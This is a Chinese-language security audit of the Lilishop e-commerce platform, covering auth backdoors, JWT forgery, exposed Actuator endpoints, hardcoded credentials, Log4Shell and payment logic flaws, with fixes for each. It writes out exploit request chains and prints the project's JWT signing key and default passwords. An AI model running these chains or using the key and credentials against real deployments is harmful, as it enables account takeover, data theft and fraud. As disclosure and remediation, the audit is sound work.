# Lilishop B2B2C 商城系统 安全审计报告

| 项目 | 内容 |
|---|---|
| 审计对象 | `/Users/ayahaoe/Downloads/github源码/lilishop` |
| 版本 / 提交 | `4.3` / `818b7cca`（master） |
| 技术栈 | Spring Boot 2.4.10、Spring Security、MyBatis-Plus、ShardingSphere-JDBC 4.0.0、Redis/Redisson、RocketMQ、Elasticsearch、Vue/uni-app |
| 模块 | `framework`、`buyer-api`、`seller-api`、`manager-api`、`common-api`、`im-api`、`consumer`、`admin` |
| 审计方式 | 白盒源码审计 + 全量依赖树 SCA（Maven dependency:tree → OSV.dev），只读，未修改任何被测文件 |
| 审计时间 | 2026-10-20 |

---

## 一、结论速览

**总体风险：严重（Critical）。当前代码不具备直接面向公网部署的安全条件。**

共确认 **6 个致命问题、22 个高危问题、21 个中危问题、9 个低危问题**；依赖侧 **363 个组件中命中 297 条已知漏洞（严重 35 / 高危 102 / 中危 135 / 低危 23 / 未标注 2）**，其中 Log4Shell、Spring4Shell、fastjson 反序列化等可直接导致服务器失陷。

最危险的三个事实：

1. **一条短信验证码后门**：`SmsUtilAliImplService.verifyCode()` 中 `code.equals("0")` 使任意手机号可用验证码 `0` 登录/重置密码，且相关接口全部在 `ignored.urls` 白名单中 —— **无需任何凭据即可接管任意买家、商家账号**。
2. **JWT 签名密钥硬编码在公开仓库**，且 `UserContext.getCurrentUser()` 解析 token 时不校验 Redis 会话；在 `im-api`/`common-api`（完全无鉴权）与所有白名单路径上，可伪造任意 `id/role` 的令牌；再结合扫码登录链，可换取受害者的**真实** token。
3. **所有服务的 Actuator 全端点未授权暴露**（`include: '*'` + `/actuator/**` permitAll），`/actuator/env`、`/actuator/heapdump` 可直接读出数据库、Redis、Jasypt、JWT、第三方支付密钥与在线 token。

### 风险分布

| 严重度 | 数量 | 典型问题 |
|---|---|---|
| 🔴 严重 | 6 | 短信万能码、JWT 伪造、im-api/common-api 零鉴权、Actuator 全暴露、生产凭据硬编码、Log4Shell |
| 🟠 高危 | 22 | 未授权 SQL 注入、XSS 过滤器绕过、支付金额不校验、银联金额写死 0、优惠券/钱包/积分/售后的并发与金额缺陷、IDOR、PII 泄露、脱敏绕过、ES 脚本注入 |
| 🟡 中危 | 21 | CORS 通配、CSRF/点击劫持、token 生命周期、验证码爆破、限流伪造、库存丢失更新、MQ 类加载 |
| 🔵 低危 | 9 | 演示账号、无 TLS、日志注入、配置卫生、Math.random 文件名等 |

### 关键攻击链

```
链 A（零凭据接管任意账号）
POST /buyer/passport/member/smsLogin?mobile=<受害者手机号>&code=0
  └─ SmsUtilAliImplService.verifyCode(): code.equals("0") == true
  └─ mobilePhoneLogin(mobile) → 返回受害者真实 accessToken/refreshToken
  └─ 或 resetByMobile + resetPassword 直接改密

链 B（伪造令牌 → 换取真实令牌）
公开仓库拿到 HMAC key → 自签 {"id":"<任意memberId>","role":"MEMBER"}
  ├─ /common/**、/im/** 无鉴权过滤器，直接冒充
  └─ POST /buyer/passport/member/app_confirm?token=<新建扫码session>&code=1
       （白名单路径，读取未校验的 getCurrentUser().id）
     POST /buyer/passport/member/session_login/<session>
       → loginWithSession() 为该 id 生成真实 Redis token

链 C（匿名读取全站敏感数据）
GET /actuator/heapdump  → 堆内存中的 DB/Redis/SMTP/JWT/支付密钥、在线 token
GET /actuator/env       → 数据源地址、账号、配置树
GET :8885/im/message?talkId=<任意> → 任意聊天记录（无鉴权）
```

---

## 二、审计范围与方法

- **代码面**：8 个 Maven 模块、1538 个 Java 文件；重点覆盖 `framework/.../common/security/**`、各 API 的 `*SecurityConfig`/`*AuthenticationFilter`、`ignored.urls`、支付插件、订单/售后/钱包/优惠券/积分、文件上传、MyBatis-Plus 分页与 Wrapper、XSS 过滤器、Redis 序列化、Actuator/Swagger/Druid/XXL-Job 配置。
- **依赖面**：`mvn dependency:tree -DappendOutput=true` 解析全部 9 个 POM 的运行时依赖（363 个唯一组件），逐条查询 OSV.dev（Maven 生态），合并去重后输出 CVSS 严重度与修复版本；另核对 `log4j-core`、`fastjson`、`spring-webmvc` 等关键组件是否真实进入 classpath。
- **验证原则**：所有结论均给出 `文件:行号`；对无法静态证明可达性的项标注 **SUSPECTED**；对确认不可利用的方向在“非问题清单”中排除，避免误报。
- **未覆盖**：动态渗透、真实支付通道联调、Redis/MySQL 实际暴露面探测、前端 Vue/uni-app 代码（不在本仓库）。

---

## 三、严重漏洞（Critical）

### C-01 短信验证码 `"0"` 万能码，可接管任意账号
**CWE-287 / CWE-330 · CONFIRMED · CVSS 9.8**

`framework/src/main/java/cn/lili/modules/sms/impl/SmsUtilAliImplService.java:126`
```java
Object result = cache.get(cacheKey(verificationEnums, mobile, uuid));
if (code.equals(result) || code.equals("0")) {   // 任意手机号、任意场景，验证码 "0" 恒通过
    cache.remove(...);
    return true;
}
```

- 唯一 `SmsUtil` 实现，无前置发码要求，验证码也未与 `uuid+mobile+scene` 强绑定（`uuid` 由客户端自选）。
- 相关接口均在白名单中：
  - `buyer-api/src/main/resources/application.yml:139` → `/buyer/passport/member/**`
  - `seller-api/src/main/resources/application.yml:122` → `/store/passport/login/**`
- 利用：
  1. `POST /buyer/passport/member/smsLogin?mobile=<受害者手机号>&code=0`（Header `uuid: x`）→ `MemberBuyerController.java:157-166` → `MemberServiceImpl.mobilePhoneLogin():290-306`，返回受害者**真实** token。
  2. `POST /buyer/passport/member/resetByMobile?mobile=<受害者>&code=0&uuid=x`（`:228-240`）→ `POST /buyer/passport/member/resetPassword?password=New&uuid=x`（`:246-250`）→ `MemberServiceImpl.resetByMobile():450-465`，直接改密。
  3. 商家端同理：`StorePassportController.smsLogin()` / 重置流程。
- 同一文件 `:111-115` 还会在测试模式强制 `111111` 并把手机号+验证码写入 INFO 日志；数据库初始化脚本 `DB/version4.3to4.4.sql:167` 默认 `"isTestModel":"true"`。

**修复**：删除 `|| code.equals("0")`；用 `MessageDigest.isEqual` 常量时间比较；验证码绑定 `mobile+scene+uuid`，5 次失败即失效；删除测试模式分支；发码与校验都加每手机号/每 IP 配额。

---

### C-02 JWT 签名密钥硬编码 + 未校验会话的 claim 解析 → 任意伪造/接管
**CWE-321 / CWE-347 / CWE-798 · CONFIRMED · CVSS 9.1**

`framework/src/main/java/cn/lili/common/security/token/SecretKeyUtil.java:19,25`
```java
byte[] encodedKey = Base64.decodeBase64("cuAihCz53DZRjZwbsGcZJ2Ai6At+T142uphtJMsk7iQ=");
```
同一密钥用于签发（`TokenUtil.java:133`）与验签（`UserContext.java:96`、三个 API 过滤器），所有环境共用，且已在公开仓库中。

问题不只在密钥泄露，更在**信任模型**：
- `UserContext.getCurrentUser()`（`:33-40`）与 `getAuthUser(String)`（`:91-104`）**只验签、不校验 Redis 会话**，直接返回 claims 中的 `AuthUser`（含 `id`、`role`、`storeId`、`isSuper`）。全仓库 **324 处**调用 `getCurrentUser()`。
- 三个过滤器虽有 Redis 校验（`BuyerAuthenticationFilter.java:102` 等），但校验失败时：
  - 先 `ResponseUtil.output(response, 403, ...)`（`:110`），
  - 却仍继续 `chain.doFilter(request, response)`（`:80`）→ **控制器照常执行，产生“盲写”**；
  - 且白名单路径本就 `permitAll`，根本不经过鉴权分支。

已核实的三条可利用路径：
| 路径 | 效果 |
|---|---|
| `GET /common/resource/fileDirectory`（common-api 无过滤器） | 伪造任意 `id` → 读取该会员的整个文件目录树 |
| `PUT /buyer/passport/member/editOwn`、`/cancellation` | 伪造 `id/username` → 修改/注销任意会员（客户端看到 403，但 DB 已写入） |
| `POST /buyer/passport/member/app_confirm` → `session_login` | 见下，最终换取**真实 token** |

**扫码登录提权链**（全部为白名单接口）：
1. `POST /buyer/passport/member/pc_session`（`:55`）→ `MemberServiceImpl.createPcSession():764-775` 返回 `QR_CODE_LOGIN_SESSION<SnowFlakeId>`。
2. `POST /buyer/passport/member/app_confirm?token=<session>&code=1`（`:125`）→ `MemberServiceImpl.appSConfirm():792-811` 读取**未校验的** `UserContext.getCurrentUser()`，把 `session.userId` 设为伪造的 `id`。
3. `POST /buyer/passport/member/session_login/<session>`（`:69`）→ `loginWithSession():814-836` 检出 `VERIFIED`，调用 `memberTokenGenerate.createToken(member,false)` → 返回受害者的合法 Redis token。

**修复**：密钥改为 KMS/Vault 按环境注入并立即轮换；JWT 增加 `jti`，所有解析入口统一走“验签 + Redis 会话校验”的单一工具类，删除 unchecked 版本；鉴权失败必须 `return`，禁止继续过滤器链；白名单路径不得读取 `getCurrentUser()`。

---

### C-03 im-api 完全无鉴权：任意读/写/删聊天记录
**CWE-306 / CWE-639 · CONFIRMED · CVSS 9.1**

`im-api/src/main/java/cn/lili/controller/security/ImSecurityConfig.java:41-46`
```java
.authorizeRequests().anyRequest().permitAll()   // 且整个模块未注册任何 JWT 过滤器
```
控制器也完全不看 `UserContext`：
- `GET /im/message/{id}` → `ImMessageController.java:32-37` 直接 `getById(id)`
- `GET /im/message?talkId=X` → `:39-44`，`MessageQueryParams.initQueryWrapper():38-54` 只按 `talk_id` 过滤，无会员维度
- `POST /im/message`（`:46-53`）、`PUT /im/message/{id}`（`:55-62`）、`DELETE /im/message/{ids}`（`:64-69`）
- `GET/DELETE /im/talk/{id}`、`/im/talk/by/user/{userId}` → `ImTalkController.java:32-77`

利用：`curl http://host:8885/im/message/<anyId>` 或 `?talkId=<any>` 匿名读取任意私聊内容；`DELETE /im/talk/{id}` 删除任意会话；`POST` 冒充任何人发消息。WebSocket 端 `/lili/webSocket/{accessToken}` 虽用 `getAuthUser(cache,...)`，但 REST 面已完全裸奔。

**修复**：注册与 buyer 一致的 JWT 过滤器 + `anyRequest().authenticated()`；所有查询按 `UserContext` 归属过滤；`WebSocketServer` 同样强校验。

---

### C-04 common-api 完全无鉴权：文件目录枚举/删除、上传
**CWE-306 · CONFIRMED · CVSS 9.0**

`common-api/src/main/java/cn/lili/controller/security/CommonSecurityConfig.java:41-46` 同样 `anyRequest().permitAll()`。

`common-api/src/main/java/cn/lili/controller/common/FileDirectoryController.java`：
- `GET /common/resource/fileDirectory`（`:36-38`）→ 仅凭 `UserContext.getCurrentUser().getId()`，配合 C-02 的伪造令牌可枚举任意会员目录；且没有过滤器兜底，响应正常返回。
- `POST/PUT`（`:40-56`）→ 以伪造身份写入目录。
- `DELETE /common/resource/fileDirectory/{id}`（`:58-68`）→ **完全不看用户**，直接 `removeById(id)`，匿名即可删除任意租户目录。

同模块还暴露：`GET /common/common/sms/{scene}/{mobile}`（`SmsController.java:38-47`，短信轰炸面）、`/common/common/site`、`/common/common/IM`。

**修复**：加 JWT 过滤器与 `authenticated()`；文件目录的增删改查全部加 owner 校验；仅保留真正公开的只读接口。

---

### C-05 Actuator 全端点未授权暴露（env / heapdump / threaddump / loggers）
**CWE-284 / CWE-200 · CONFIRMED · CVSS 9.0**

- 所有模块 `management.endpoints.web.exposure.include: '*'`：
  `config/application.yml:20-21`、`buyer-api:30`、`manager-api:23`、`seller-api:23`、`common-api:23`、`consumer:26`、`im-api:23`。
- 所有模块 `ignored.urls` 都包含 `/actuator**` 与 `/actuator/**`，最终执行 `registry.antMatchers(url).permitAll()`（`BuyerSecurityConfig.java:51-52`、`ManagerSecurityConfig.java:55-56`、`StoreSecurityConfig.java:62-63`）。
- Actuator 通过 `framework/pom.xml` 的 `spring-boot-admin-starter-client` 传递进入 classpath（依赖树已确认 `spring-boot-starter-actuator:2.4.10` 为 compile）。
- 未配置独立 `management.server.port`，即与业务同端口（8885/8887/8888/8889/8890）。

直接后果：
| 端点 | 泄露 |
|---|---|
| `/actuator/heapdump` | 堆内存：DB/Redis/SMTP/Jasypt/JWT/LBS 密钥、在线 accessToken |
| `/actuator/env` | 数据源 URL/用户名、配置树（Boot 2.4 对部分 key 做脱敏，但不足以防护） |
| `/actuator/configprops` | 全部配置属性 |
| `/actuator/threaddump`、`/beans`、`/mappings` | 内部结构、调用栈 |
| `POST /actuator/loggers` | 动态调日志级别（可配合放大日志注入） |

**修复**：`exposure.include: health`；只 permit `/actuator/health`；管理端点迁移到内网端口/网络策略；生产环境移除 SBA client 或加认证。

---

### C-06 生产配置硬编码且已公开的凭据（数据库 root / Redis / SMTP / LBS / Jasypt）
**CWE-798 / CWE-522 · CONFIRMED · CVSS 9.0**

| 凭据 | 位置 | 说明 |
|---|---|---|
| MySQL `root` / `lilishop` | `config/application.yml:77-78` 及 buyer/manager/seller/common/consumer/im 各 yml | 最高权限账户，`useSSL=false&allowPublicKeyRetrieval=true` |
| Redis `lilishop` | `config/application.yml:47` 等 7 处 | Redis 可写即可投毒缓存/伪造会话 |
| SMTP 授权码 | `config/application.yml:26-27`（`lifenlong@foxmail.com` / `dirp…`） | 可冒充该邮箱发信、钓鱼、密码重置滥用 |
| Druid `druid/druid` | `config/application.yml:99-100` 等 8 处 | 控制台若启用即被接管 |
| Jasypt `lili` | `config/application.yml:211` 等 9 处 | 全仓库 `ENC(` 出现 0 次，加密形同虚设 |
| QQ LBS key/sk | `config/application.yml:240-241` 等 6 个模块 | 配额盗用、定位接口滥用 |
| XXL-Job `admin/111111` + 空 accessToken | `xxl-job/db/xxl_job.sql:233`、`xxl-job/application.properties:55` | 可触发任意执行器任务 |
| SBA `admin/admin` | `admin/src/main/resources/application.properties:8-9` | 聚合所有服务 Actuator |

`config/application.yml` 已被提交进公开仓库；`git log -p --all` 未发现密钥被移除过，说明历史中一直存在，**轮换后仍需清理历史**。

**修复**：立即轮换以上全部凭据；改用 Secret Manager/环境变量按环境注入；数据库使用最小权限账户并开启 TLS；Jasypt 主密钥不得入库；公开仓库需做历史清洗（BFG/filter-repo）。

---

### C-07 Log4Shell：`log4j-core 2.13.3` 在运行时 classpath
**CWE-502 / CWE-917 · CONFIRMED（组件在 classpath）· CVSS 10.0**

依赖树确认：`org.apache.logging.log4j:log4j-core:2.13.3:compile`，由 **`com.huaweicloud:esdk-obs-java:3.20.6.2`（华为 OBS SDK）** 传递引入（`esdk-obs-java` 的 POM 显式声明 `log4j-core/log4j-api 2.13.2`，被 Spring Boot BOM 提升为 2.13.3），出现在 framework 及全部 API 模块。

- CVE-2021-44228（CVSS 10.0）、CVE-2021-45046、CVE-2021-45105 均命中。
- **不止是“误引入”**：OBS SDK 自带 `com/obs/log/Log4j2Logger.class`、`com/obs/services/Log4j2Configurator.class`，即会直接调用 log4j2 API。一旦 OBS 日志开启，SDK 记录的 bucket/object key/endpoint 等攻击者可控字符串会进入 log4j2 的 lookup 解析 → Log4Shell 可达。
- 代码中没有 `log4j2.xml`，Log4j2Configurator 是否默认开启需在部署环境确认；但该组件与使用方式已构成**可直接导致 RCE 的高危暴露面**，必须优先排除。
- 同类：`commons-text 1.9`（CVE-2022-42889，9.8）也在 classpath，代码中未使用 `StringSubstitutor`，可达性低但建议移除或升级 1.10.0。

**修复**：在 `alipay-sdk-java` 上 `exclude` `log4j-core`/`log4j-api`，或统一升级 log4j2 ≥ 2.17.1；`commons-text` 升级 1.10.0 或移除。

---

## 四、高危漏洞（High）

### H-01 XSS 过滤器可被完全绕过，且放行 iframe/style
**CWE-79 · CONFIRMED**

`framework/src/main/java/cn/lili/common/security/filter/XssHttpServletRequestWrapper.java:252-267`
```java
PolicyFactory policy = new HtmlPolicyBuilder()
        .allowElements(allowedTags)                 // 含 iframe、img、video、a
        .allowAttributes(allowAttributes).onElements(linkTags)  // 含 style/src/href
        .allowStyling()
        .toFactory();
value = policy.sanitize(value);
return HtmlUtil.unescape(value);                    // ← 把净化后的实体又还原成原始标签
```
- 最后一步 `HtmlUtil.unescape()` 会把 `&lt;script&gt;` 还原为 `<script>`，**直接抵消 OWASP sanitizer 的转义**。
- `allowElements` 明确放行 `iframe`，`allowAttributes` 放行 `style`，可做点击劫持/样式注入。
- 只处理 JSON 顶层字符串字段（`getInputStream()` 中仅遍历第一层 `Map`），嵌套对象/数组、multipart、部分 header 均不处理。
- 该过滤器还会**篡改正常业务数据**（商品描述、文章内容被二次编码/解码），属于设计错误：XSS 应在输出编码，而不是改写输入。

**修复**：移除输入改写式过滤器；改用输出侧 CSP + 上下文编码（Vue 默认转义）；富文本在**存储前**用白名单净化且**不要 unescape**；增加 `Content-Security-Policy`。

---

### H-02 支付回调不校验金额，订单可被低价标记为已支付
**CWE-354 / CWE-345 · CONFIRMED（缺失控制）**

- 支付宝：`framework/.../payment/kit/plugin/alipay/AliPayPlugin.java:303-331`
  RSA2 验签正确（`:309`），`total_amount` 解析为 `totalAmount`（`:323`）后放进 `PaymentSuccessParams`，但**从未与订单 `flowPrice` 比较**，直接 `paymentService.success()`（`:327`）。
- 微信：`WechatPlugin.java:596-617`，SDK 验签正确，`totalAmount`（`:603`）同样被忽略。
- `PaymentSuccessParams.getPrice()` 全仓库**无任何调用**；`PaymentServiceImpl.success():29-45` → `OrderCashier.paymentSuccess():94-105` → `OrderServiceImpl.payOrder():400-416` 只按订单号置 `PAID`。
- 雪上加霜：第三方 `out_trade_no` 是随机 SnowFlake（`AliPayPlugin.java:87/123/161`），**不是订单号**；订单唯一关联是客户端可控的 `passback_params`/`attach`。

**利用（条件：某支付方式允许实付金额与下单金额不一致，如 0.01 元测试商品/优惠渠道）**：构造一笔签名合法、金额 0.01 元、`attach=orderType=ORDER&sn=<高价订单>` 的回调，POST 到 `/buyer/payment/cashier/notify/ALIPAY` → 高价订单变 `PAID`，`flowPrice` 不变。
**修复**：回调中强制 `abs(paidAmount - order.flowPrice) < 0.01`，不符即拒绝并告警；下单时持久化 `outTradeNo ↔ orderSn` 映射，回调按映射取单，不信任 `attach`。

---

### H-03 银联插件金额写死 `"0"`，且回调是空实现
**CWE-840 / CWE-472 · CONFIRMED**

`framework/.../payment/kit/plugin/unionpay/UnionPayPlugin.java`
```java
.total_fee("0")   // :77、:112、:168 三处，cashierParam.getPrice() 计算后完全未使用
```
- `verifyNotify():209-231` 校验 MD5 后**不做任何订单状态变更**（没有 `paymentService.success`）。
- `:124-132` 验签失败分支也未中止。

后果：银联渠道所有订单按 0 元下单；即使付款成功订单也不会变 `PAID`，会被超时任务取消并回滚库存 —— 直接资损 + 账实不符。
**修复**：使用服务端金额（分）；验签失败立即返回；回调中带金额调用 `paymentService.success` 并校验金额。

---

### H-04 优惠券领取存在检查-后写入竞态，可无限领券
**CWE-362 / CWE-841 · CONFIRMED**

- `MemberCouponServiceImpl.java:62-77` `checkCouponLimit()` 先 `count()` 再比较 `couponLimitNum`/`publishNum`（TOCTOU）。
- `:355-364` `receiverCoupon()`：校验 → `save(memberCoupon)` → `couponService.receiveCoupon(couponId,1)`。
- `CouponServiceImpl.java:92-99` `receivedNum` 是“读-改-写”（`getReceivedNum()+receiveNum`），**没有 `WHERE received_num < publish_num`**，也没有唯一键/锁；全仓库唯一 Redisson 锁只在 `WalletPlugin.java:106`。

**利用**：对 `couponLimitNum=1` 的券并发 50 次 `GET /buyer/promotion/coupon/receive/{id}` → 生成数十张可用券，`received_num` 超过发行量。
**修复**：唯一索引 `(coupon_id, member_id, seq)` 或 Redis `SETNX`；用 `UPDATE li_coupon SET received_num=received_num+1 WHERE id=? AND (publish_num=0 OR received_num<publish_num)` 并检查影响行数；事务内先扣库存再插领取记录。

---

### H-05 钱包提现/扣款是“读-改-写”，且支付密码从不校验
**CWE-362 / CWE-840 · CONFIRMED**

`framework/.../wallet/serviceimpl/MemberWalletServiceImpl.java`
- `:132-146` `reduce()`：查余额 → 比较 → `setMemberWallet(旧值-金额)` → `updateById`（**绝对写回旧读值**）。
- `:259-313` `applyWithdrawal()`：余额检查后 `save` 申请单 + `reduceWithdrawal()`；`:151-167` 同样是读-改-写。
- `walletPassword` 只在 `MemberWalletBuyerController.java:141` 修改时比对旧密码，`WalletPlugin` 支付与提现**从不校验支付密码**。

**利用**：余额 10000，并发两次 `POST /buyer/wallet/wallet/withdrawal?price=9999` → 两笔都通过，冻结 19998；且任何泄露的买家 JWT 即可把余额提到攻击者支付宝（`realName/connectNumber` 由调用方填写）。
**修复**：`UPDATE ... SET member_wallet=member_wallet-? WHERE member_id=? AND member_wallet>=?` + 影响行数判断，或乐观锁版本号；每次余额变动加分布式锁；提现与钱包支付强制校验支付密码并限错。

---

### H-06 售后数量无下界，负数可重置计数并重复退款
**CWE-20 / CWE-840 · CONFIRMED**

`framework/.../order/aftersale/serviceimpl/AfterSaleServiceImpl.java:553`
```java
if (afterSaleDTO.getNum() > (orderItem.getNum() - orderItem.getReturnGoodsNumber())) {
    throw new ServiceException(ResultCode.AFTER_GOODS_NUMBER_ERROR);
}
```
只校验上界，`num=-2` 可通过；`num=null` 直接 NPE。
- `:471-478` 当 `num != orderItem.num` 时 `applyRefundPrice = num * unitPrice` → 产生**负退款额**。
- `:509-510` `returnGoodsNumber += num`、`refundPrice += applyRefundPrice`；`:677-701` 依据该值重算状态，`0` 会回到 `NOT_APPLIED`。
- `review():232-282` 只校验 `actualRefundPrice <= afterSale.flowPrice`。

**利用（商品 2 件 ×100 元）**：`num=2` 申请 → `num=-2` 重置 → 再 `num=2` 申请；审核两笔有效申请，各退 200 → **一单退 400**。
**修复**：`num` 必须 `1 <= num <= 剩余可退`；退款额完全由服务端按单价计算，忽略客户端 `applyRefundPrice`；DB 增加 `CHECK(num>0)`；同一 `orderItemSn` 的活跃售后记录求和后校验。

---

### H-07 积分扣减永不失败（不足时钳制为 0），可零积分换购
**CWE-840 · CONFIRMED**

`framework/.../member/serviceimpl/MemberServiceImpl.java:517-552`
```java
currentPoint = member.getPoint() - point < 0 ? 0 : member.getPoint() - point;  // :533
...
return true;                                                                    // :546
```
调用方 `TradeServiceImpl.pointPretreatment():203-221` 依赖返回 `false` 才抛 `PAY_POINT_ENOUGH`，因此**永远不会失败**。
**利用**：持有 500 积分，并发两笔 500 积分的积分商品订单 → 两单都创建成功（第二单扣到 0 仍返回 true）。
**修复**：`UPDATE li_member SET point=point-?, total_point=total_point-? WHERE id=? AND point>=?`，以影响行数决定成败；下单事务内重新校验。

---

### H-08 自动/邀请发券绕过所有限额且存在竞态
**CWE-362 / CWE-840 · CONFIRMED**

- `CouponActivityServiceImpl.java:363-401` `sendCoupon()` 直接 `saveBatch`，**没有** `checkCouponLimit`、没有 `publishNum` 校验、没有每会员上限；`:391` 仅做计数自增。
- `MemberCouponSignServiceImpl.java:42-74` 先 `list(memberId)` 再 `saveBatch`，表**无唯一索引**（`DB/version4.2.5to4.3.sql:5-12` 只有主键）。
- 入口：`CouponBuyerController.java:64-83`（`GET /buyer/promotion/coupon/activity`，白名单精确路径，仍需 JWT）。

**利用**：活动期间并发 30 次请求 → 领取 30 倍配置数量，并突破发行总量。
**修复**：`(member_id, coupon_activity_id)` 唯一索引 + `INSERT IGNORE`/`ON DUPLICATE KEY`；库存与限领在同一事务内原子扣减；接口改 POST 并做幂等。

---

### H-09 manager 白名单不区分 HTTP 方法 → 未授权写 + 未授权重建 ES 索引
**CWE-306 / CWE-862 · CONFIRMED**

- `manager-api/src/main/resources/application.yml:125` 放行裸路径 `/manager/other/customWords`；`ManagerSecurityConfig.java:55-56` 用 `antMatchers(url).permitAll()` **不限定方法**。
- `CustomWordsController.java:75-87` 同时提供 `@PostMapping`/`@PutMapping` → 匿名即可写入搜索词典。
- `manager-api/.../application.yml:124` 放行 `/manager/other/elasticsearch` → `ElasticsearchController.java:29-33` 调用 `esGoodsIndexService.init()`；`EsGoodsIndexServiceImpl.init():149-164` 设置 10 分钟构建标记并 `initIndex():520-535` **删除/重建索引** → 反复调用可造成搜索不可用/数据丢失。

**修复**：白名单一律限定 `HttpMethod.GET`；删除这两个业务侵入型白名单，改用内部签名/定时任务触发。

---

### H-10 越权（IDOR）集合
**CWE-639 · CONFIRMED**

| 接口 | 问题 | 证据 |
|---|---|---|
| `GET /store/clerk/{id}` | 不校验 `store_id`，返回他店店员的手机号 | `ClerkStoreController.java:65-70` → `ClerkServiceImpl.java:133-152`（`:137` 直接回填 mobile） |
| `GET /buyer/order/getPackage/{orderSn}`、`/getTracesList/{orderSn}` | 缺少 `OperationalJudgment`，可读他人包裹、收件人手机号、物流轨迹 | `OrderBuyerController.java:151-163`；对比同文件 `:115-133` 有校验 |
| `GET /buyer/payment/cashier/tradeDetail?sn=`、`/result?sn=` | 不校验 `order.memberId`，泄露金额/商品/支付状态 | `CashierController.java:43-48,100-104` → `OrderCashier.java:52-91,107-118` |
| `DELETE /common/resource/fileDirectory/{id}` | 无任何归属校验 | `FileDirectoryController.java:58-68` |
| `GET /im/**` | 无鉴权、无归属 | 见 C-03 |

**修复**：所有按 `id/sn` 取数的接口统一走 `OperationalJudgment.judgment()`（注意其内部也依赖 token，需先修复 C-02）；列表查询强制拼 `store_id`/`member_id` 条件。

---

### H-11 未授权泄露会员 PII + BCrypt 密码哈希
**CWE-306 / CWE-200 / CWE-522 · CONFIRMED**

`buyer-api/.../passport/MemberBuyerController.java:309-314`
```java
@GetMapping("/getImUserDetail/{memberId}")
public ResultMessage<Member> getImUserDetail(@PathVariable String memberId) {
    return ResultUtil.data(memberService.getById(memberId));   // 无 token、无归属校验
}
```
- 路径 `/buyer/passport/member/**` 在白名单（`application.yml:139`），**匿名可访问**。
- 返回实体 `framework/.../member/entity/dos/Member.java:37-38` 的 `password` 字段无 `@JsonIgnore` → 直接回传 BCrypt 哈希；手机号虽被 `@Sensitive` 脱敏，但用户名、昵称、地区、生日、积分、哈希全部泄露。
- 同时该接口使 `memberId` 可枚举，为 C-02/H-10 提供输入。

**修复**：`@JsonProperty(access = WRITE_ONLY)` / `@JsonIgnore` 密码字段；该接口加认证与归属校验；返回专用 VO 而非 DO。

---

### H-12 脱敏机制可绕过且覆盖不足；订单导出泄露全量 PII
**CWE-200 / CWE-693 · CONFIRMED**

`framework/.../security/sensitive/SensitiveJsonSerializer.java:69-92`
- `:74-76` `authUser == null` 时直接**不脱敏** → 任何未认证响应中的 `@Sensitive` 字段都是明文。
- `:79-82` STORE 角色仅在 `sensitiveLevel == 2` 时脱敏，而部署配置为 `1`（`config/application.yml:231`、`deploy-api.yml:341`）→ 商家可见客户完整手机号。
- `:91` BUYER 永不脱敏。
- 覆盖面仅 15 个注解；`Order.java:98,101` 的 `consigneeName/consigneeMobile` **未加注解**；`AdminUser` 未覆盖。

订单导出：`OrderServiceImpl.java:1234-1278` 生成 xlsx，表头含“收件人/收件人手机号/详细地址”（`:1276-1278`），直接写原始值；Jackson 注解对文件导出不生效。入口 `OrderManagerController.java:66-69`、`OrderStoreController.java:214-217`。

**修复**：脱敏改为默认拒绝（除非显式授权角色），无认证上下文一律脱敏；订单收件人字段补注解；导出前按角色二次脱敏并记录审计/限流。

---

### H-13 `isSuper` 为 null 时权限校验整体失效（fail-open）
**CWE-636 / CWE-863 · 模式 CONFIRMED，利用 SUSPECTED（依赖脏数据）**

`manager-api/.../ManagerAuthenticationFilter.java:97`、`seller-api/.../StoreAuthenticationFilter.java:142`
```java
if (Boolean.FALSE.equals(authUser.getIsSuper())) {  // null 时为 false → 整个权限块被跳过
    ... 菜单/URL 权限校验 ...
}
```
`AdminUserDTO.isSuper` 无默认值（`AdminUserDTO.java:53`），`saveAdminUser():218-221` 原样拷贝；若创建时未赋值，DB 为 NULL → token 中 `isSuper=null` → 该管理员**绕过全部菜单权限**。店员 `Clerk.isSuper` 同理。
**修复**：改为 `if (!Boolean.TRUE.equals(authUser.getIsSuper()))`；DB 列 `NOT NULL DEFAULT 0`；创建/更新时强制赋值。

---

### H-14 无登录锁定 + 滑块验证码可爆破 + 限流 key 可伪造
**CWE-307 / CWE-804 · CONFIRMED**

- `CachePrefix.LOGIN_TIME_LIMIT`（`CachePrefix.java:66`）**全仓库零使用**；`MemberServiceImpl.usernameLogin():151-163`、`usernameStoreLogin():192-205`、`AdminUserServiceImpl.login():116-132`、`SeatServiceImpl.usernameLogin():66-78` 均只做 BCrypt 比对，无失败计数/锁定。
- 滑块验证码 `VerificationServiceImpl.preCheck():137-150` 仅在**成功**时删除挑战，失败不做任何计数；容差 `faultTolerant=3`（`VerificationCodeProperties.java:36`），`SliderImageController.java:37-42` 允许 **600 次/分钟** → 平均几十次即可命中 `randomX`。
- 限流 key 取自 `IpUtils.getIpAddress():41-49`，直接信任 `X-Forwarded-For`/`Proxy-Client-IP` → 每请求换头即绕过。

**利用**：`POST /common/common/slider/LOGIN` 爆破 xPos 通过验证 → `POST /buyer/passport/member/userLogin` 无限次尝试密码。
**修复**：账号+IP 双维度失败锁定/指数退避；验证码失败即失效并计数；`preCheck` 限 10 次/分；仅在可信代理后解析 XFF。

---

### H-15 fastjson 1.2.78 + 全局 autotype 白名单 + Redis 反序列化
**CWE-502 · CONFIRMED（组件与配置），利用 SUSPECTED**

- `framework/.../cache/config/redis/FastJsonRedisSerializer.java:31,42`
  ```java
  JSON.toJSONString(t, SerializerFeature.WriteClassName, ...)   // 写入 @type
  return (T) JSON.parseObject(str, clazz);                      // 反序列化
  ```
- `RedisConfig.java:90-91`
  ```java
  ParserConfig.getGlobalInstance().addAccept("cn.lili.");
  ParserConfig.getGlobalInstance().addAccept("cn.hutool.json.");
  ```
  全局开启 autotype 并放行 `cn.lili.*`。fastjson 1.2.78 存在 CVE-2022-25845（autotype 绕过，修复 1.2.83）及更新漏洞。
- 触发条件：能向 Redis 写入任意 value（Redis 弱口令 `lilishop`、未授权访问、SSRF 打 Redis）即可构造 `@type` 触发反序列化链；业务侧 `cache.get()` 在大量请求路径上。
- 另有 10 余处 `JSON.parseObject()` 解析第三方响应/消息（`KdniaoPlugin.java:72,200`、`WebSocketServer.java:99` 等），若响应可控同样进入 autotype 路径。

**修复**：升级 fastjson ≥ 1.2.83 或迁移 Jackson；移除 `WriteClassName` 与全局 `addAccept`；Redis 设强口令、禁止公网访问、开启 ACL；统一使用 `JSON.parseObject(str, clazz, Feature.DisableSpecialKeyDetect)`。

---

